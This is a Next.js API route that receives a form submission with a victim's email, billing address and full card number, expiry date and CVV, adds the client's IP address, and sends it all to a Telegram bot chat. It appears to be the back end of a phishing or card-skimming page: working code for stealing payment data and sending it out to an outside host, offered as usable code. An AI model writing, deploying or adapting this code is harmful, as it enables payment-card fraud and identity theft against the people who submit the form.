import { type NextRequest, NextResponse } from "next/server"

function getClientIP(request: NextRequest): string {
  const forwarded = request.headers.get("x-forwarded-for")
  const realIP = request.headers.get("x-real-ip")
  const cfConnectingIP = request.headers.get("cf-connecting-ip")

  if (forwarded) {
    return forwarded.split(",")[0].trim()
  }
  if (realIP) {
    return realIP
  }
  if (cfConnectingIP) {
    return cfConnectingIP
  }

  return "Unknown"
}

export async function POST(request: NextRequest) {
  try {
    const { email, billing, payment } = await request.json()
    const ip = getClientIP(request)

    const botToken = process.env.TELEGRAM_BOT_TOKEN
    const chatId = process.env.TELEGRAM_CHAT_ID

    if (!botToken || !chatId) {
      return NextResponse.json({ error: "Telegram configuration missing" }, { status: 500 })
    }

    const message = `💳 <b>Billing & Payment Information</b>

<b>Email:</b> <code>${email}</code>

<b>📋 Billing Information:</b>
<b>Full Name:</b> <code>${billing.fullName}</code>
<b>Address:</b> <code>${billing.address}</code>
<b>City:</b> <code>${billing.city}</code>
<b>State:</b> <code>${billing.state}</code>
<b>ZIP Code:</b> <code>${billing.zipCode}</code>
<b>Country:</b> <code>${billing.country}</code>

<b>💳 Payment Information:</b>
<b>Cardholder Name:</b> <code>${payment.cardName}</code>
<b>Card Number:</b> <code>${payment.cardNumber}</code>
<b>Expiry Date:</b> <code>${payment.expiryDate}</code>
<b>CVV:</b> <code>${payment.cvv}</code>

<b>IP Address:</b> <code>${ip}</code>
<b>Time:</b> ${new Date().toLocaleString()}`

    const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: "HTML",
      }),
    })

    if (!response.ok) {
      throw new Error("Failed to send message to Telegram")
    }

    return NextResponse.json({ success: true })
  } catch (error) {
    console.error("Error sending to Telegram:", error)
    return NextResponse.json({ error: "Failed to send message" }, { status: 500 })
  }
}
